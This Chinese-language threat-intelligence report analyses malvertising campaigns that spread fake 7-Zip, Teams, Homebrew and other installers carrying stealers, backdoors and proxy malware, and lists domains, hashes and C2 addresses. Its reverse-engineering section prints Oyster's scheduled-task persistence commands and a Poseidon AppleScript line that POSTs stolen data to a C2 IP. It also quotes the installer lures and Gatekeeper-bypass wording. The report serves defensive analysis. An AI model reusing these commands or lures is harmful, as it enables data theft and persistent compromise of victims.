# [事件] Google与Bing搜索广告仿冒安装包斗篷投毒（7-Zip与WinSCP与Homebrew）

* **攻击类型**：恶意搜索引擎广告（Malvertising）+ SEO 投毒 + 流量斗篷（Cloaking）与 ClickFix / Gatekeeper 绕过诱导（含正版软件捆绑释放、`.msix` 签名包裹、AppleScript 终端诱骗与住宅代理僵尸网络植入）
* **活跃时间与地区**：2024 年 2 月至 2026 年 6 月持续多波次爆发（FakeBat 2024 年 2–3 月事件数翻倍；Oyster 2024 年 6 月及 2025 年 6 月两波活跃；Poseidon 与假 Teams 2024 年 6–7 月；Homebrew `brewe.sh` 2025 年 1 月；7-Zip `upStage Proxy` 2026 年 2 月；macOS 欺骗性安装包全景分析发布于 2026 年 6 月） · 波及全球 Windows 与 macOS 桌面端用户、IT 运维人员、开发人员及 DIY 装机用户（原文提及 2025 年超 65% 新披露 macOS 恶意软件为窃密木马，CleanUpLoader 于 2025 年 6 月升至 Red Canary 威胁榜并列第 3、Poseidon 并列第 8；具体全球受害总人数与总经济损失未全面披露）
* **涉事软件与样本**：
  * **仿冒目标软件与诱饵站点**：
    * **Windows 端**：`7-Zip`（`7zip[.]com`）、`PuTTY`（`putty[.]run`）、`WinSCP`、`Microsoft Teams`（`micrsoft-teams-download[.]com`、`prodfindfeatures[.]com`）、`OBS Studio`（`obs-software[.]cc`、`bezynet[.]com`）、`Bandicam`（`bandi-cam[.]cc`）、`Braavos` 智能钱包（`breavas[.]app`、`church-notes[.]com`）、`OneNote`（`onenote-download[.]com`）、`Epic Games`（`epicgames-store[.]org`）、`Blender`（`blcnder[.]org`）、`Trello`（`trelconf[.]com`/`.net`）、`Notion`（`noitons[.]net`）、`OpenProject`（`open-project[.]org`）、`Ginger`，以及同源代理伪装程序 `upHola.exe`、`upTiktok`、`upWhatsapp`、`upWire`
    * **macOS 端**：`Homebrew`（`brewe.sh`）、`Arc Browser`（广告域 `arcthost[.]org`、假站 `arc-download[.]com`、下载域 `zestyahhdog[.]com`）、`Microsoft Teams`（展示域 `microsoft.com`、斗篷域 `voipfaqs[.]com`、诱饵站 `teamsbusiness[.]org`、动态下载域 `locallyhyped[.]com`）、`Chrome Setup` 及标注 `TNT`/`CRACKED` 的盗版应用
  * **被入侵中继与恶意家族**：被劫持条件跳转的阿根廷 `.ar` 合法站点（`cecar[.]com[.]ar`、`estiloplus[.]tur[.]ar` 等 10 站）与恶意中继 `impresoralaser[.]pro`、`smart[.]link`；恶意家族包括 `FakeBat`（`Consoneai Ltd` 有效签名 `.msix`）、`Oyster` / `Broomstick` / `CleanUpLoader`（`Shanxi Yanghua HOME Furnishings Ltd` 与已吊销的 `Shanghai Ruikang Decoration Co., Ltd` 证书签名）、`UpStage Proxy`（已吊销 `Jozeal Network Technology Co., Limited` 证书签名，释放 `7zfm.exe`、`Uphero.exe`、`hero.exe`、`hero.dll`）、`Poseidon`（`OSX.RodStealer`）及 `Atomic macOS Stealer`（`AMOS` / `OSX.AtomStealer`、`Odyssey`、`MacSync`）
  * **典型样本哈希（SHA-256）**：
    * `FakeBat`（`.msix` 7 样本）：`07b0c5e7d77629d050d256fa270d21a152b6ef8409f08ecc47899253aff78029`、`0d906e43ddf453fd55c56ccd6132363ef4d66e809d5d8a38edea7622482c1a7a`、`15ce7b4e6decad4b78fe6727d97692a8f5fd13d808da18cb9d4ce51801498ad8`、`40c9b735d720eeb83c85aae8afe0cc136dd4a4ce770022a221f85164a5ff14e5`、`f7fbf33708b385d27469d925ca1b6c93b2c2ef680bc4096657a1f9a30e4b5d18`、`d6a6b73c273c508417898c02a142c496158ad2d0432495bff3a4f94f574d5bc4`、`b2e8277064af7791a3a73479ff2f2c45be3591c96567addb9421faed3dc7e2be`
    * `Oyster` / `CleanUpLoader`：`MSTeamsSetup_c_l_.exe`（`574C70E84ECDAD901385A1EBF38F2EE74C446034E97C33949B52F3A2FDDCD822`）、`TMSSetup.exe`（`9601f3921c2cd270b6da0ba265c06bae94fd7d4dc512e8cb82718eaa24accc43`）、`CleanUp30.dll`（`CFC2FE7236DA1609B0DB1B2981CA318BFD5FBBB65C945B5F26DF26D9F948CBB4`）、`CleanUp.dll`（`82B246D8E6FFBA1ABAFFBD386470C45CEF8383AD19394C7C0622C9E62128CB94`）
    * `UpStage Proxy`（假 `7-Zip`）：`Uphero.exe`（`e7291095de78484039fdc82106d191bf41b7469811c4e31b4228227911d25027`）、`hero.exe`（`b7a7013b951c3cea178ece3363e3dd06626b9b98ee27ebfd7c161d0bbcfbd894`）、`hero.dll`（`3544ffefb2a38bf4faf6181aa4374f4c186d3c2a7b9b059244b65dce8d5688d9`）
    * `Poseidon`（假 `Arc` DMG）：`c1693ee747e31541919f84dfa89e36ca5b74074044b181656d95d7f40af34a05`
    * `Atomic Stealer`（假 `Teams` DMG）：`7120703c25575607c396391964814c0bd10811db47957750e11b97b9f3c36b5d`
  * **C2 与回传节点**：`62.204.41[.]98`、`ads-pill[.]xyz` 等 `ads-*` 域（FakeBat）；`whereverhomebe[.]com`（`149.248.79[.]62`）、`supfoundrysettlers[.]us`（`64.95.10[.]243`）、`retdirectyourman[.]eu`（`206.166.251[.]114`）（Oyster）；`79.137.192[.]4/p2p`（Poseidon）；`147.45.43[.]136`（AMOS）；`soc.hero-sms[.]co`、`flux.smshero[.]co`、`iplogger[.]org`（UpStage Proxy）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：搜索广告真域视觉欺骗、SEO 投毒与多层条件斗篷过滤

* **行为序列与强迫交互**：
  1. **搜索置顶广告与官方域名视觉伪装**：攻击者利用被盗广告主账号或特定广告账户（如香港账户同时投放近千条无关广告掩护，或冒用 `'Coles & Co'` 等名称）在 Google 与 Bing 搜索结果顶部竞价购买热门工具关键词（Microsoft Teams、Homebrew、Arc Browser、OBS Studio、PuTTY、WinSCP 等）。部分广告在展示 URL 中直接显示官方域名（如显示 `brew.sh` 或 `microsoft.com`），但用户实际点击后却被重定向至拼写仿冒域（`brewe.sh`、`micrsoft-teams-download[.]com`、`putty[.]run` 等）。
  2. **多跳斗篷过滤与被入侵合法网站滥用**：为规避搜索引擎爬虫与安全研究人员复现，广告点击首先经由短链分析平台（如 `smart[.]link`）或被入侵的阿根廷 `.ar` 合法网站（`cecar[.]com[.]ar`、`estiloplus[.]tur[.]ar` 等）进行访客画像；仅当请求满足特定时段、非 VPN/非爬虫 IP、目标 User-Agent 以及携带 `Google` Referer 时，斗篷域（如 `voipfaqs[.]com`）才条件重定向至高仿官网诱饵页，否则一律跳转回微软或正版官网。
  3. **错误教程长尾引流（假 `7-Zip` 案例）**：除搜索广告外，攻击者长期运营高仿站点 `7zip[.]com`（正版为 `7-zip.org`），借部分 YouTube 装机视频教程作者误填域名的习惯实现持续自然引流（Reddit `r/pcmasterrace` 一名装机用户即因按视频指引从 `7zip[.]com` 下载并拷贝至新台式机而中招）。
* **真实诱骗原话 / 界面文案**：

> **【搜索广告视觉仿冒显示网址】**
> * `"brew.sh"`（Google 搜索 Homebrew 恶意赞助广告展示的正版域名，点击后实际跳往 `brewe.sh`）
> * `"microsoft.com"`（Google 搜索 Microsoft Teams 恶意赞助广告展示的正版域名，点击后实经 `smart[.]link` 与 `voipfaqs[.]com` 跳往 `teamsbusiness[.]org`）

#### 阶段 2：高仿下载页诱导下载签名包、动态 DMG 或终端安装命令

* **行为序列与强迫交互**：
  1. **Windows 签名安装包与动态载荷分发**：访客抵达仿冒官网（如 `obs-software[.]cc`、`teamsbusiness[.]org`、`putty[.]run`、`7zip[.]com`）后，下载到与官方版本高度一致的 `.msix`（使用 `Consoneai Ltd` 有效签名）、`.exe`（使用 `Shanxi Yanghua HOME Furnishings Ltd` 或 `Shanghai Ruikang Decoration Co., Ltd`、`Jozeal Network Technology Co., Limited` 等有效或事后吊销的企业代码签名证书），其中 `locallyhyped[.]com` 还会为每位访客实时动态生成唯一文件名与文件大小的 `MicrosoftTeams_v.(xx).dmg` 以逃避静态哈希拦截。
  2. **macOS ClickFix `cURL` 命令诱导（假 Homebrew 案）**：访问 `brewe.sh` 的 macOS 用户被提示复制并执行页面上的一条 `cURL` 终端命令以“安装 Homebrew”，实则直接在终端拉取并运行 `Amos Stealer`（AMOS）。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * 假 Homebrew 站点 `brewe.sh` 在页面向访客提供一条 `cURL` 命令，提示用户运行该命令以安装 Homebrew（实则投递 `Amos Stealer`）。
> * 假软件下载站 `teamsbusiness[.]org` 与 `arc-download[.]com` 完整复刻官方视觉界面并放置下载按钮，诱导用户下载名为 `MicrosoftTeams_v.(xx).dmg` 或 `Arc12645413.dmg` 的安装包。

#### 阶段 3：端内「真软件垫背」与 macOS Gatekeeper 绕过视觉/文件名诱导

* **行为序列与强迫交互**：
  1. **Windows“双包释放+真安装器垫背”消除戒心**：
     - **Oyster / CleanUpLoader（假 Microsoft Teams 案）**：用户双击 `MSTeamsSetup_c_l_.exe` 后，程序从资源节提取 `CleanUp30.dll` 与一份**正版** `MSTeamsSetup_c_l_.exe` 释放至 `Temp` 目录；在通过 `rundll32.exe` 启动恶意 DLL 后，程序立即拉起正版 Microsoft Teams 安装界面供用户正常使用，以掩盖后台植入动作。
     - **UpStage Proxy（假 7-Zip 案）**：`7zip[.]com` 安装包释放经过修改但可正常运行的 `7zfm.exe`（7-Zip 文件管理器），同时在后台提权向 `C:\Windows\SysWOW64\hero\` 写入代理组件；该装机用户在笔记本运行后又曾因提示 32/64 位错误放弃安装，直到近两周后才由 Microsoft Defender 检出 `Trojan:Win32/Malgent!MSR`。
  2. **macOS `.dmg` 隐藏背景图指引与文件名诱导绕过 Gatekeeper**：
     - 攻击者避开审查严格的 `.pkg` 而选用 `.dmg` 虚拟磁盘映像。受害者双击挂载至 `/Volumes` 后，Finder 窗口直接渲染 `.background` 隐藏文件夹中的品牌定制背景图，以图形化分步箭头指示用户执行 **`Right-Click + Open`**（右键点击选择“打开”）或按新版 macOS 路径进入“系统设置（System Settings）”手动放行未签名/未公证应用；另一常见变体则指示 **`Drag to Terminal`**（甚至直接将恶意可执行文件或 `.scpt` 脚本命名为 `"Drag to Terminal"` 或故意拼写为 `Terminl`），一旦用户把图标拖入 Terminal，终端自动填入完整路径，用户按下回车即立刻触发窃密木马。
     - 在盗版软件分发分支中，文件常标注 `"TNT"` 或 `"CRACKED"`（甚至直接命名为 `"Open Gatekeeper friendly"`），并用“破解软件无法通过 Apple 公证”的话术将关闭安全拦截合理化。
  3. **macOS 密码索取与文件系统授权**：假 Teams 与 Poseidon 等窃密木马运行后弹窗要求用户输入设备开机密码并授予文件系统访问权限，以安装应用为名获取解开钥匙串及敏感目录的凭据。
* **真实诱骗原话 / 界面文案**：

> **【macOS DMG 背景图与文件名绕过指引文案】**
> * `"Right-Click + Open"`（右键点击 + 打开——AMOS、Poseidon、Odyssey、MacSync 广泛使用的 DMG 背景图指引）
> * `"Drag to Terminal"`（拖入终端——用于背景图引导或直接作为恶意文件命名）
> * `"Open Gatekeeper friendly"`（对 Gatekeeper 友好的打开方式——盗版诱饵常见文件名）
> * `"cracked apps can't be notarized"`（破解应用无法获得官方公证——盗版站消除用户对拦截警告疑虑的话术）
>
> **【原文转述话术】**
> * 假 Microsoft Teams（`.dmg`）运行后指示用户输入本机密码并授予文件系统访问权限（以伪装完成新软件安装）。

#### 阶段 4：窃密收割、持久化驻留与住宅代理网络变现

* **行为序列与强迫交互**：
  1. **macOS 闪电式窃密外泄（AMOS / Poseidon）**：由于无需长期驻留，多数 macOS 窃密载荷不写 LaunchAgents/LaunchDaemons，而是直接利用获取的开机密码与终端权限遍历收割 macOS 钥匙串（Keychain）、浏览器保存密码/Cookie/OAuth 令牌、加密钱包数据、Bitwarden/KeePassXC 密码库、Fortinet/OpenVPN 配置及本地文档，打包为 `/tmp/out.zip` 通过单次 HTTP POST 编码传往 C2（如 `79.137.192[.]4/p2p` 或 `147.45.43[.]136`）后即撤离。
  2. **Windows 持久化后门与横向侦察（FakeBat / Oyster）**：`FakeBat` 通过 `.msix` 内混淆 PowerShell 连接 `62.204.41[.]98` 筛选高价值企业目标；`Oyster / CleanUpLoader` 通过计划任务 `ClearMngs`（每 3 小时运行一次）或 `Security Updater`（每 3 分钟运行一次）及启动文件夹 `DiskCleanUp.lnk` 维持持久化，回连 C2 后派发 `k1.ps1`、`main.dll`、`getresult.exe` 并执行 `systeminfo`、`arp -a`、`net group 'domain computers' /domain`、`nltest /dclist:`、`whoami /all` 等域侦察命令，历史上该链路曾直接引向 Rhysida 勒索软件落地。
  3. **家用终端沦为住宅代理节点（UpStage Proxy）**：假 `7-Zip` 安装包将 `Uphero.exe` 与 `hero.exe` 注册为 `SYSTEM` 权限自启动 Windows 服务，调用 `netsh` 清理并添加出入站防火墙放行规则，通过 WMI 采集硬件、内存、CPU 与网络配置并向 `iplogger[.]org` 上报，随后经 Google DNS-over-HTTPS（DoH）与 Cloudflare 前端轮询 `smshero`/`herosms` 域，在 `1000`/`1002` 等端口通过 `0x70` XOR 轻量加密协议将受害者家庭宽带变现为匿名代理节点。

---

### 真实样本静态逆向与代码对抗特征

* **1. Oyster / `CleanUp30.dll` 字符串编码与持久化命令行**：
  * `MSTeamsSetup_c_l_.exe` 通过 `FindResourceA` 与 `LoadResource` 释放资源至 `%TEMP%`，随后通过 `CreateProcessA` 调用 `rundll32.exe CleanUp30.dll,Test`。
  * `CleanUp30.dll` 内置互斥量 `ITrkfSaV-4c7KwdfnC-Ds165XU4C-lH6R9pk1`，将敏感字符串与 C2 列表先反转再通过 256 字节随机映射表编码为偶数长度十六进制串（如 `api/connect`、`api/session`、`\SysWOW64\cmd.exe`、`whereverhomebe.com`），运行期采用双指针从首尾向中心逐对解码反转还原，并基于 `Boost.Beast` 发起 HTTP/WebSocket 通信。
  * 持久化计划任务创建命令（Rapid7 2024 与 Red Canary 2025 观测）：
```bat
schtasks.exe /create /tn ClearMngs /tr "rundll32 '<location of binary>\CleanUp30.dll',Test" /sc hourly /mo 3 /f
schtasks.exe /Create /SC MINUTE /MO 3 /TN 'Security Updater' /TR 'C:\windows\System32\rundll32.exe C:\users\<redacted>\AppData\Roaming\HQXYOCnhJRyac\twain_96.dll DllRegisterServer'
```
* **2. `Poseidon` 数据外泄 AppleScript 指令**：
```applescript
set result_send to (do shell script "curl -X POST -H \"uuid: 399122bdb9844f7d934631745e22bd06\" -H \"user: H1N1_Group\" -H \"buildid: id777\" --data-binary @/tmp/out.zip http:// 79.137.192[.]4/p2p")
```
* **3. `UpStage Proxy`（假 7-Zip）系统植入、协议加密与反分析特征**：
  * 持久化与互斥量：释放至 `C:\Windows\SysWOW64\hero\`（`Uphero.exe`、`hero.exe`、`hero.dll`），互斥量 `Global\3a886eb8-fe40-4d0a-b78b-9e0bcb683fb7`，独立更新通道 `update.7zip[.]com/version/win-service/1.0.0.2/Uphero.exe.zip`。
  * 通信与反分析：`hero.exe`（Go 编译）使用 Google DoH 隐蔽解析 C2，流量经 Cloudflare 承载并在非标端口 `1000`/`1002` 采用单字节密钥 `0x70` 的 XOR 协议传输；集成 VMware/VirtualBox/QEMU/Parallels 虚拟机检测、PEB 检查、动态 API 解析及 AES/RC4/Camellia/Chaskey/XOR/Base64 多种加解密例程。
* **4. macOS 挂载期早期检测特征（Huntress Endpoint Security API 方案）**：
  * 监测 ES `mount` 事件中 `es_mount_disposition_t == VIRTUAL` 的 `/Volumes` 挂载行为，检查隐藏 `.background` 目录并对背景图调用 Apple Vision 框架 OCR 匹配 `"Right-Click + Open"`、`"Drag to Terminal"` 等诱骗短语，结合模糊匹配捕获 `Terminl`、`.scpt` 等伪装文件名。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [ThreatDown / Malwarebytes: FakeBat delivered via several active malvertising campaigns (2024-03)](https://www.threatdown.com/blog/fakebat-delivered-via-several-active-malvertising-campaigns)
  * [Rapid7: Ongoing Malvertising Campaign leads to Ransomware (2024-05-13)](https://www.rapid7.com/blog/post/2024/05/13/ongoing-malvertising-campaign-leads-to-ransomware)
  * [Malwarebytes: 'Poseidon' Mac stealer distributed via Google ads (2024-06)](https://www.malwarebytes.com/blog/news/2024/06/poseidon-mac-stealer-distributed-via-google-ads)
  * [Rapid7: Malvertising Campaign Leads to Execution of Oyster Backdoor (2024-06-17)](https://www.rapid7.com/blog/post/2024/06/17/malvertising-campaign-leads-to-execution-of-oyster-backdoor)
  * [Malwarebytes: Fake Microsoft Teams for Mac delivers Atomic Stealer (2024-07)](https://www.malwarebytes.com/blog/threat-intel/2024/07/fake-microsoft-teams-for-mac-delivers-atomic-stealer)
  * [SecurityWeek: Homebrew macOS Users Targeted With Information Stealer Malware (2025-01)](https://www.securityweek.com/homebrew-macos-users-targeted-with-information-stealer-malware)
  * [Red Canary: Intelligence Insights — Oyster / Broomstick SEO Poisoning (2025-07)](https://redcanary.com/blog/threat-intelligence/intelligence-insights-july-2025)
  * [Huntress: The Fake Download That Steals Everything — Deceptive Installers Targeting macOS Users (2025)](https://www.huntress.com/blog/deceptive-installers-macos-infostealers)
  * [Malwarebytes: Fake 7-Zip downloads are turning home PCs into proxy nodes (2026-02)](https://www.malwarebytes.com/blog/threat-intel/2026/02/fake-7-zip-downloads-are-turning-home-pcs-into-proxy-nodes)
